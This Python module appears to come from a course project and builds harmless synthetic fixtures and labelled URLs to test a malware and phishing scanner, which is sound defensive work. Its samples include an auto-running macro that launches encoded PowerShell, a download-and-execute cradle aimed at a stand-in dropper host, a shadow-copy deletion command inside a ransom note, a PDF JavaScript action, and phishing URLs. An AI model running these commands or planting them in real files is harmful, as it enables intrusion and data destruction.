"""Builders for HARMLESS synthetic test files.

None of these files contain working malicious code. They only contain the
byte patterns and strings that the scanner looks for, so the detection logic
can be tested and evaluated safely (CN5010 rule: no real malware).
"""
import io
import struct
import zipfile

# Split so this file is not flagged by antivirus on disk.
EICAR = b"X5O!P%@AP[4\\PZX54(P^)7CC)7}$EICAR-STANDARD-" + b"ANTIVIRUS-TEST-FILE!$H+H*"
KNOWN_BAD = b"CN5010 synthetic known-bad sample - harmless test content\n"  # hash is in data/ioc/hash_iocs.csv


def minimal_pe(sections=(b".text", b".data"), extra=b"", signed=False, timestamp=1700000000) -> bytes:
    """A structurally valid but non-functional 32-bit PE header (it cannot run)."""
    dos = bytearray(64)
    dos[0:2] = b"MZ"
    struct.pack_into("<I", dos, 0x3C, 64)
    coff = struct.pack("<4sHHIIIHH", b"PE\x00\x00", 0x14C, len(sections), timestamp, 0, 0, 224, 0x0102)
    opt = bytearray(224)
    struct.pack_into("<H", opt, 0, 0x10B)
    if signed:
        struct.pack_into("<II", opt, 96 + 4 * 8, 0x400, 0x100)
    sec = b"".join(name.ljust(8, b"\x00") + b"\x00" * 32 for name in sections)
    return bytes(dos) + coff + bytes(opt) + sec + extra


def minimal_png() -> bytes:
    return bytes.fromhex(
        "89504e470d0a1a0a0000000d4948445200000001000000010806000000"
        "1f15c4890000000d49444154789c6360000002000154a24f5d0000000049454e44ae426082")


def minimal_pdf(body: bytes = b"") -> bytes:
    return (b"%PDF-1.4\n1 0 obj << /Type /Catalog /Pages 2 0 R " + body + b" >> endobj\n"
            b"2 0 obj << /Type /Pages /Kids [] /Count 0 >> endobj\ntrailer << /Root 1 0 R >>\n%%EOF\n")


def ooxml(kind="word", macro: bytes = None, extra_members=None) -> bytes:
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w", zipfile.ZIP_DEFLATED) as z:
        z.writestr("[Content_Types].xml", "<?xml version='1.0'?><Types/>")
        z.writestr(f"{kind}/document.xml", "<doc>Quarterly report</doc>")
        if macro is not None:
            z.writestr(f"{kind}/vbaProject.bin", macro)
        for name, data in (extra_members or {}).items():
            z.writestr(name, data)
    return buf.getvalue()


def plain_zip(members: dict) -> bytes:
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w", zipfile.ZIP_DEFLATED) as z:
        for name, data in members.items():
            z.writestr(name, data)
    return buf.getvalue()


MACRO_CODE = (b"Attribute VB_Name = \"ThisDocument\"\r\nSub AutoOpen()\r\n"
              b"  Set sh = CreateObject(\"WScript.Shell\")\r\n"
              b"  sh.Run \"powershell -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAKQA=\"\r\nEnd Sub\r\n")

PS_CRADLE = (b"$u = 'http://dropper-cdn.example/stage2.ps1'\r\n"
             b"IEX (New-Object Net.WebClient).DownloadString($u)\r\n")

RANSOM_NOTE = (b"!!! YOUR FILES HAVE BEEN ENCRYPTED !!!\n"
               b"To decrypt your files send 0.1 bitcoin. Contact: payme.onion\n"
               b"(simulated note) vssadmin delete shadows /all /quiet\n")


def labelled_file_samples(include_eicar=False):
    """(filename, bytes, expected label) for tests and evaluation."""
    s = [
        ("meeting_notes.txt", b"Agenda: CN5010 project sync.\nAction items: write tests.\n", "Clean"),
        ("logo.png", minimal_png(), "Clean"),
        ("report.pdf", minimal_pdf(), "Clean"),
        ("report.docx", ooxml("word"), "Clean"),
        ("budget.xlsx", ooxml("xl"), "Clean"),
        ("hello.ps1", b"param($Name='World')\r\nWrite-Host \"Hello $Name\"\r\n", "Clean"),
        ("photos.zip", plain_zip({"a.png": minimal_png(), "b.txt": b"caption"}), "Clean"),
        ("data.csv", b"id,name,score\n1,alice,90\n2,bob,85\n", "Clean"),
        ("signed_tool.exe", minimal_pe(signed=True), "Clean"),
        ("invoice.pdf", minimal_pe(), "Suspicious"),                      # PE disguised as PDF
        ("holiday_photo.jpg.exe", minimal_pe(), "Suspicious"),             # double extension
        ("notes‮txt.exe", minimal_pe(), "Suspicious"),                # right-to-left override
        ("auto_form.pdf", minimal_pdf(b"/OpenAction << /S /JavaScript /JS (app.alert(1)) >>"), "Suspicious"),
        ("packed.exe", minimal_pe(sections=(b"UPX0", b"UPX1")), "Suspicious"),
        ("injector.dll", minimal_pe(extra=b"VirtualAllocEx\x00WriteProcessMemory\x00CreateRemoteThread\x00"), "Suspicious"),
        ("installer.zip", plain_zip({"setup.exe": minimal_pe(), "readme.txt": b"run setup"}), "Suspicious"),
        ("invoice_macro.docx", ooxml("word", MACRO_CODE), "Malicious"),
        ("update.ps1", PS_CRADLE, "Malicious"),
        ("README_DECRYPT.txt", RANSOM_NOTE, "Malicious"),
        ("known_bad.bin", KNOWN_BAD, "Malicious"),
    ]
    if include_eicar:
        s.append(("eicar.com", EICAR, "Malicious"))
    return s


LABELLED_URLS = [
    ("https://www.google.com/search?q=cn5010", "Clean"),
    ("https://github.com/VirusTotal/yara", "Clean"),
    ("https://www.uel.ac.uk/", "Clean"),
    ("https://en.wikipedia.org/wiki/Phishing", "Clean"),
    ("https://docs.python.org/3/library/zipfile.html", "Clean"),
    ("https://accounts.google.com/signin", "Clean"),
    ("https://stackoverflow.com/questions/tagged/python", "Clean"),
    ("http://example.com/", "Clean"),
    ("https://news.bbc.co.uk/sport", "Clean"),
    ("https://www.paypal.com/eg/home", "Clean"),
    ("http://paypal-account-verify.example.xyz/login/secure", "Suspicious"),
    ("https://xn--pypal-4ve.com/signin/verify-account", "Suspicious"),
    ("https://login.microsoftonline.com.secure-session.top/auth?redirect=https://evil.example", "Suspicious"),
    ("https://drive-files-share.example/download/Q3_report.pdf.exe", "Suspicious"),
    ("javascript:alert(document.cookie)", "Suspicious"),
    ("https://bit.ly/3xYzAbC", "Suspicious"),
    ("http://192.0.2.15:8080/office365/login.php", "Malicious"),
    ("https://www.paypal.com@203.0.113.5/account/update", "Malicious"),
    ("http://malware-drop.example/payload/invoice.exe", "Malicious"),
    ("http://198.51.100.23/bins/loader.sh", "Malicious"),
    ("http://c2-beacon.invalid/gate.php", "Malicious"),
    ("https://secure-paypa1-login.test/webscr/verify", "Malicious"),
]
